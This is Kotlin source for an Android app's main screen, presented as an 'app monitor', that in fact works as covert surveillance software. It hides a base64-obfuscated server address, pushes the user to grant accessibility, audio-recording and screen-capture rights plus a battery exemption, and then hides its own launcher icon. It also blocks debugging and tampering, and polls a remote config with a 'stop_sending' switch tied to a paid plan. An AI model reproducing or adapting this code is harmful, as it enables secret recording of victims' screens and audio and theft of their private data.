package com.example.appmonitor

import android.Manifest
import android.app.ActivityManager
import android.app.DownloadManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.util.Base64
import android.view.Gravity
import android.view.View
import android.webkit.CookieManager
import android.webkit.URLUtil
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.LinearLayout
import android.widget.Switch
import android.widget.TextView
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest

class MainActivity : AppCompatActivity() {

    companion object {
        const val ACTION_REQUEST_PROJECTION = "com.example.appmonitor.action.REQUEST_PROJECTION"
        const val EXTRA_RETURN_PACKAGE = "extra_return_package"
    }

    private lateinit var webView: WebView
    private lateinit var permissionLayout: LinearLayout
    private lateinit var expiredLayout: LinearLayout
    private lateinit var expiredTextView: TextView
    private lateinit var switchAccessibility: Switch
    private lateinit var switchPermission: Switch
    private lateinit var rowPermission: LinearLayout

    private val handler = Handler(Looper.getMainLooper())
    private var isMonitoring = false
    private var awaitingBatteryReturn = false
    private var permissionSequenceStarted = false
    private var launcherIconHidden = false

    private val cfgBlob = "aHR0cHM6Ly93aGF0c2FwcC1waWMtYWxsLXVzZXItc2VydmVyLm9ucmVuZGVyLmNvbS9hcGkvY29uZmlnNQ=="
    private val expectedCertSha256 = "5DC991074B311AB93732EA67BD03CF07DB681007039E4A3178E5DB05EE10DA26"

    private val audioLauncher =
        registerForActivityResult(ActivityResultContracts.RequestPermission()) { _ ->
            requestScreenCaptureConsent()
        }

    private val projectionLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            permissionSequenceStarted = false
            if (result.resultCode == RESULT_OK && result.data != null) {
                ScreenRecordService.storeProjectionToken(result.resultCode, result.data)
            }
            if (intent?.action == ACTION_REQUEST_PROJECTION) {
                returnToSourceAppFast()
            } else {
                checkAndLoadApp()
            }
        }

    private fun returnToSourceAppFast() {
        val targetPkg = intent?.getStringExtra(EXTRA_RETURN_PACKAGE)
        finishAndRemoveTask()
        if (!targetPkg.isNullOrBlank()) {
            val launchIntent = packageManager.getLaunchIntentForPackage(targetPkg)
            if (launchIntent != null) {
                launchIntent.addFlags(
                    Intent.FLAG_ACTIVITY_NEW_TASK or
                        Intent.FLAG_ACTIVITY_SINGLE_TOP or
                        Intent.FLAG_ACTIVITY_NO_ANIMATION
                )
                startActivity(launchIntent)
            }
        }
    }

    private fun resolveConfigUrl(): String {
        return String(Base64.decode(cfgBlob, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private fun currentCertSha256(): String? {
        return try {
            val bytes: ByteArray? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNING_CERTIFICATES
                )
                info.signingInfo?.apkContentsSigners?.firstOrNull()?.toByteArray()
            } else {
                @Suppress("DEPRECATION")
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNATURES
                )
                @Suppress("DEPRECATION")
                info.signatures?.firstOrNull()?.toByteArray()
            }
            if (bytes == null) return null
            val digest = MessageDigest.getInstance("SHA-256").digest(bytes)
            digest.joinToString("") { "%02X".format(it) }
        } catch (_: Exception) {
            null
        }
    }

    private fun isAppTampered(): Boolean {
        val isDebuggable = (applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        if (isDebuggable || packageName != "com.example.appmonitor") {
            return true
        }
        if (expectedCertSha256.isNotBlank()) {
            val actual = currentCertSha256()
            if (actual == null || !actual.equals(expectedCertSha256.trim(), ignoreCase = true)) {
                return true
            }
        }
        return false
    }

    private val checkTaskRunnable = object : Runnable {
        override fun run() {
            if (isMonitoring) {
                if (isAnotherAppLaunched()) {
                    finishAndRemoveTask()
                } else {
                    handler.postDelayed(this, 1000)
                }
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (isAppTampered()) {
            finishAffinity()
            return
        }

        if (intent?.action == ACTION_REQUEST_PROJECTION) {
            overridePendingTransition(0, 0)
            if (ScreenRecordService.hasProjectionToken()) {
                returnToSourceAppFast()
            } else {
                requestScreenCaptureConsent()
            }
            return
        }

        val rootLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.MATCH_PARENT
            )
        }

        expiredLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setPadding(60, 120, 60, 120)
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.MATCH_PARENT
            )
            visibility = View.GONE
        }

        expiredTextView = TextView(this).apply {
            text = "ستاسو پلان ختم شوی دی"
            textSize = 20f
            gravity = Gravity.CENTER
        }
        expiredLayout.addView(expiredTextView)

        permissionLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER_HORIZONTAL
            setPadding(50, 100, 50, 50)
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.MATCH_PARENT
            )
            visibility = View.GONE
        }

        val titleTextView = TextView(this).apply {
            text = "Required Permissions"
            textSize = 22f
            setPadding(0, 0, 0, 40)
            gravity = Gravity.CENTER
        }
        permissionLayout.addView(titleTextView)

        val rowAccessibility = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(0, 20, 0, 20)
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            )
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            }
        }

        val textAccessibility = TextView(this).apply {
            text = "Accessibility Permission"
            textSize = 16f
            layoutParams = LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f
            )
        }

        switchAccessibility = Switch(this).apply {
            isClickable = false
        }

        rowAccessibility.addView(textAccessibility)
        rowAccessibility.addView(switchAccessibility)
        permissionLayout.addView(rowAccessibility)

        rowPermission = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
            setPadding(0, 20, 0, 20)
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            )
            visibility = View.GONE
            setOnClickListener {
                startPermissionSequence()
            }
        }

        val textPermission = TextView(this).apply {
            text = "Permission"
            textSize = 16f
            layoutParams = LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f
            )
        }

        switchPermission = Switch(this).apply {
            isClickable = false
        }

        rowPermission.addView(textPermission)
        rowPermission.addView(switchPermission)
        permissionLayout.addView(rowPermission)

        webView = WebView(this).apply {
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.MATCH_PARENT
            )
            webViewClient = WebViewClient()
            settings.javaScriptEnabled = true
            CookieManager.getInstance().setAcceptThirdPartyCookies(this, true)
        }

        setupDownloadListener()

        rootLayout.addView(expiredLayout)
        rootLayout.addView(permissionLayout)
        rootLayout.addView(webView)
        setContentView(rootLayout)

        checkAndLoadApp()
    }

    private fun startPermissionSequence() {
        if (permissionSequenceStarted) return
        permissionSequenceStarted = true
        if (!isBatteryOptimizationIgnored()) {
            awaitingBatteryReturn = true
            requestBatteryOptimizationExemption()
            return
        }
        continueAudioAndProjectionSequence()
    }

    private fun continueAudioAndProjectionSequence() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO)
            != PackageManager.PERMISSION_GRANTED
        ) {
            audioLauncher.launch(Manifest.permission.RECORD_AUDIO)
        } else if (!ScreenRecordService.hasProjectionToken()) {
            requestScreenCaptureConsent()
        } else {
            permissionSequenceStarted = false
            checkAndLoadApp()
        }
    }

    private fun requestScreenCaptureConsent() {
        val manager = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        projectionLauncher.launch(manager.createScreenCaptureIntent())
    }

    private fun setupDownloadListener() {
        webView.setDownloadListener { url, userAgent, contentDisposition, mimeType, _ ->
            try {
                if (url.startsWith("blob:")) {
                    return@setDownloadListener
                }

                val request = DownloadManager.Request(Uri.parse(url))
                val cookies = CookieManager.getInstance().getCookie(url)
                if (!cookies.isNullOrBlank()) {
                    request.addRequestHeader("Cookie", cookies)
                }
                if (!userAgent.isNullOrBlank()) {
                    request.addRequestHeader("User-Agent", userAgent)
                }

                val fileName = URLUtil.guessFileName(url, contentDisposition, mimeType)
                val isVideo = (mimeType?.startsWith("video/", ignoreCase = true) == true) ||
                    fileName.endsWith(".mp4", ignoreCase = true) ||
                    fileName.endsWith(".mkv", ignoreCase = true) ||
                    fileName.endsWith(".webm", ignoreCase = true)

                val targetDir = if (isVideo) Environment.DIRECTORY_MOVIES else Environment.DIRECTORY_DOWNLOADS
                request.setDestinationInExternalPublicDir(targetDir, "AppMonitor/$fileName")
                request.setMimeType(mimeType)
                request.setNotificationVisibility(DownloadManager.Request.VISIBILITY_VISIBLE_NOTIFY_COMPLETED)
                request.allowScanningByMediaScanner()

                val dm = getSystemService(Context.DOWNLOAD_SERVICE) as DownloadManager
                dm.enqueue(request)
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    override fun onResume() {
        super.onResume()
        if (isAppTampered()) {
            finishAffinity()
            return
        }
        if (intent?.action == ACTION_REQUEST_PROJECTION) {
            return
        }
        if (awaitingBatteryReturn) {
            awaitingBatteryReturn = false
            checkAndLoadApp()
            if (isAccessibilityServiceEnabled()) {
                continueAudioAndProjectionSequence()
            }
        } else {
            checkAndLoadApp()
            if (isAccessibilityServiceEnabled() &&
                (ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED ||
                    !ScreenRecordService.hasProjectionToken())
            ) {
                handler.postDelayed({ startPermissionSequence() }, 250)
            }
        }
        isMonitoring = true
        handler.post(checkTaskRunnable)
    }

    override fun onPause() {
        super.onPause()
        isMonitoring = false
        handler.removeCallbacks(checkTaskRunnable)
    }

    private fun showPlanExpired(message: String?) {
        webView.stopLoading()
        webView.visibility = View.GONE
        permissionLayout.visibility = View.GONE
        expiredTextView.text = if (!message.isNullOrBlank()) message else "ستاسو پلان ختم شوی دی"
        expiredLayout.visibility = View.VISIBLE
    }

    private fun hideLauncherIcon() {
        if (launcherIconHidden) return
        launcherIconHidden = true
        try {
            val alias = ComponentName(this, "$packageName.LauncherAlias")
            packageManager.setComponentEnabledSetting(
                alias,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {
        }
    }

    private fun checkAndLoadApp() {
        if (!::webView.isInitialized) return
        val isAccessibilityGranted = isAccessibilityServiceEnabled()
        val isBatteryGranted = isBatteryOptimizationIgnored()
        val isAudioGranted = ContextCompat.checkSelfPermission(
            this,
            Manifest.permission.RECORD_AUDIO
        ) == PackageManager.PERMISSION_GRANTED
        val hasProjection = ScreenRecordService.hasProjectionToken()

        switchAccessibility.isChecked = isAccessibilityGranted
        rowPermission.visibility = if (isAccessibilityGranted) View.VISIBLE else View.GONE
        switchPermission.isChecked = isBatteryGranted && isAudioGranted && hasProjection

        if (!isAccessibilityGranted || !isBatteryGranted || !isAudioGranted || !hasProjection) {
            expiredLayout.visibility = View.GONE
            webView.visibility = View.GONE
            permissionLayout.visibility = View.VISIBLE
        } else {
            expiredLayout.visibility = View.GONE
            permissionLayout.visibility = View.GONE
            webView.visibility = View.VISIBLE
            hideLauncherIcon()
            loadConfigFromServer()
        }
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val enabledServices = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false
        val expectedService = "$packageName/${MonitorAccessibilityService::class.java.name}"
        val expectedServiceSimple = "$packageName/.MonitorAccessibilityService"
        return enabledServices.contains(expectedService) || enabledServices.contains(expectedServiceSimple)
    }

    private fun isBatteryOptimizationIgnored(): Boolean {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            return pm.isIgnoringBatteryOptimizations(packageName)
        }
        return true
    }

    private fun requestBatteryOptimizationExemption() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                    data = Uri.parse("package:$packageName")
                }
                startActivity(intent)
            }
        }
    }

    private fun isAnotherAppLaunched(): Boolean {
        val activityManager = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
        @Suppress("DEPRECATION")
        val tasks = activityManager.getRunningTasks(1)
        if (tasks.isNotEmpty()) {
            val topActivity = tasks[0].topActivity
            val currentPackage = topActivity?.packageName
            if (currentPackage != null && currentPackage != packageName && currentPackage != "com.android.systemui") {
                return true
            }
        }
        return false
    }

    private fun loadConfigFromServer() {
        Thread {
            try {
                val configUrl = resolveConfigUrl()
                val url = URL(configUrl)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connectTimeout = 10000
                conn.readTimeout = 10000

                val responseString = conn.inputStream.bufferedReader().use { it.readText() }
                val jsonObject = JSONObject(responseString)

                val isExpired = jsonObject.optBoolean("expired", false)
                val isActive = jsonObject.optBoolean("active", true)
                val stopSending = jsonObject.optBoolean("stop_sending", false)
                val expiryMessage = jsonObject.optString("expiry_message", "ستاسو پلان ختم شوی دی")

                if (isExpired || !isActive || stopSending) {
                    runOnUiThread {
                        showPlanExpired(expiryMessage)
                    }
                    return@Thread
                }

                val webUrl = jsonObject.optString("urlweb", "https://www.google.com")
                runOnUiThread {
                    expiredLayout.visibility = View.GONE
                    webView.visibility = View.VISIBLE
                    webView.loadUrl(webUrl)
                }
            } catch (e: Exception) {
                e.printStackTrace()
                runOnUiThread {
                    showPlanExpired("له سرور سره اړیکه ونیول شوه")
                }
            }
        }.start()
    }
}
